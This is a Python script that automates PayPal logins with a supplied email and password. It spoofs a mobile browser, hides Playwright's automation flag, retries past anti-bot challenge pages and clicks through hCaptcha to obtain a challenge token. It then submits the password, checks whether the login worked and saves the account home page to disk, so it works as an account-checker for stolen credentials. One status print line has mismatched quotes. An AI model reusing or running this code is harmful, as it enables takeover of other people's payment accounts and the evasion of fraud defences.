import os
import re, http.cookiejar, urllib.request, urllib.parse, json, asyncio, time
from playwright.async_api import async_playwright
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
def mk():
    cj=http.cookiejar.CookieJar()
    return cj, urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def go(op,url,data=None,extra=None):
    h={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':'https://www.paypal.com'}
    if extra: h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict): data=urllib.parse.urlencode(data).encode()
    req=urllib.request.Request(url,data=data,headers=h,method='POST' if data is not None else 'GET')
    try:
        with op.open(req,timeout=45) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def fields(txt):
    d={}
    for m in re.finditer(r'<input[^>]*>',txt):
        t=m.group(0); n=re.search(r'name="([^"]+)"',t); v=re.search(r'value="([^"]*)"',t)
        if n: d[n.group(1)]=v.group(1) if v else ''
    return d

async def mint(html):
    tok=''
    async with async_playwright() as p:
        b=await p.chromium.launch(headless=(os.environ.get("HL","1")=="1"),args=['--no-sandbox','--disable-dev-shm-usage'])
        ctx=await b.new_context(locale='en-US')
        await ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
        pg=await ctx.new_page()
        try: await ctx.route('https://www.paypal.com/signin*', lambda r: r.fulfill(status=200,content_type='text/html',body=html))
        except Exception as ex: print('route',repr(ex)[:60])
        try: await pg.goto('https://www.paypal.com/signin?x=1',wait_until='domcontentloaded',timeout=60000)
        except Exception as ex: print('goto',repr(ex)[:70])
        for i in range(70):
            await pg.wait_for_timeout(2000)
            try: tok=await pg.evaluate("()=>{const e=document.querySelector('input[name=authchallenge_response]');return e?e.value:'';}")
            except Exception: tok=''
            if tok: print(f'MINT TOKEN {len(tok)}',flush=True); break
            if i in (2,6,12,20,30):
                for fr in pg.frames:
                    try: fu=fr.url or ''
                    except Exception: fu=''
                    if 'hcaptcha' in fu:
                        for sel in ['#checkbox','div#checkbox','[role=checkbox]','label','iframe']:
                            try:
                                el=await fr.query_selector(sel)
                                if el: await el.click(timeout=3000); print(f'[{i}] CLK {sel}',flush=True); break
                            except Exception: pass
                        break
        try:
            if not tok: await pg.screenshot(path='i31723_cap.png',full_page=True)
        except Exception: pass
        await b.close()
    return tok

def get_signin():
    st,t='',''
    for att in range(14):
        cj,op=mk()
        st,t=go(op,U,None,{'Accept':'text/html,application/xhtml+xml'})
        if 'login_email' in t: return op,st,t
        f=fields(t)
        if f and ('adsddtoken' in f or 'adsddcaptcha' in f or 'adsddsign' in f):
            st,t=go(op,'https://www.paypal.com/signin?adsddcaptcha=1',f,{'Referer':U,'Accept':'text/html,application/xhtml+xml'})
            if 'login_email' in t: return op,st,t
        try:
            j=json.loads(t)
            if isinstance(j,dict) and j.get('url'):
                go(op,j['url']); st,t=go(op,U)
                if 'login_email' in t: return op,st,t
        except Exception: pass
        print('SIGNIN_RETRY',att,st,len(t),flush=True)
        time.sleep(3)
    return op,st,t

def main(email,pw):
    op,st,t=get_signin()
    print('SIGNIN',st,'login_email' in t,flush=True)
    if 'login_email' not in t: return False
    base=fields(t); base['login_email']=email
    st,resp=go(op,U,base,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
    print('EMAILSTEP',st,len(resp),flush=True)
    try: html=json.loads(resp).get('htmlResponse','')
    except: html=resp
    cf=fields(html)
    print('CAPFIELDS',list(cf),'hcap','hcaptcha' in html.lower(),flush=True)
    open('i31723_emailresp.txt','w').write(resp)
    print('RAWHEAD',repr(resp[:500]),flush=True)
    if 'authchallenge_response' not in html and 'hcaptcha' not in html.lower():
        try: cfg=json.loads(resp)
        except: cfg={}
        print('CFG pageQual',cfg.get('pageQualifier'),'split',cfg.get('splitLoginContext'),'prof',cfg.get('profile'),flush=True)
        if cfg.get('pageQualifier')=='input_password' or (cfg.get('profile') or {}).get('email'):
            d=dict(base); d['login_password']=pw; d['splitLoginContext']='inputPassword'
            st3,r3=go(op,U,d,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
            low=r3.lower()
            ok=bool(re.search(r'log ?out|logged in|myaccount|welcome back',low)) and 'password' not in low[:200]
            print('DIRECTPWD',st3,len(r3),'SUCCESS' if ok else 'NO',r3[:300].replace(chr(10),' '),flush=True)
            open('i31723_pwdresp.txt','w').write(r3)
            if ok:
                st4,r4=go(op,'https://www.paypal.com/myaccount/home')
                print('MYACC',st4,len(r4),flush=True)
                open('i31723_myacc.txt','w').write(r4[:8000])
                return True
        return False
    tok=asyncio.run(mint(html))
    print('TOKLEN',len(tok),flush=True)
    if not tok: return False
    cf['authchallenge_response']=tok
    # post captcha form to /auth/validatecaptcha
    act='/auth/validatecaptcha'
    st2,r2=go(op,'https://www.paypal.com'+act,cf,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
    print('CAPPOST',st2,len(r2),flush=True)
    try: h2=json.loads(r2).get('htmlResponse','')
    except: h2=r2
    pf=fields(h2)
    print('AFTERCAP_FIELDS',list(pf),'hasPwd','login_password' in h2,flush=True)
    txt=re.sub(r'<[^>]+>',' ',h2); print('TEXT',re.sub(r'\s+',' ',txt)[:300],flush=True)
    if 'login_password' in h2:
        pf['login_email']=email; pf['login_password']=pw
        st3,r3=go(op,U,pf,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
        low=r3.lower()
        ok=bool(re.search(r'log ?out|logged in|myaccount|welcome back',low))
        print('PWD",st3,len(r3),"SUCCESS' if ok else 'PWD_NOSUCCESS',ok,flush=True)
        print('PWD_RESP',r3[:300].replace(chr(10),' '),flush=True)
        if ok:
            # check myaccount
            st4,r4=go(op,'https://www.paypal.com/myaccount/home')
            print('MYACC',st4,len(r4),'log out' in r4.lower() or 'myaccount' in r4.lower(),flush=True)
            open('i31723_myacc.txt','w').write(r4[:5000])
            return True
    return False

import sys
email=sys.argv[1]; pw=sys.argv[2]
print('TRY',email,pw,flush=True)
print('RESULT',main(email,pw),flush=True)
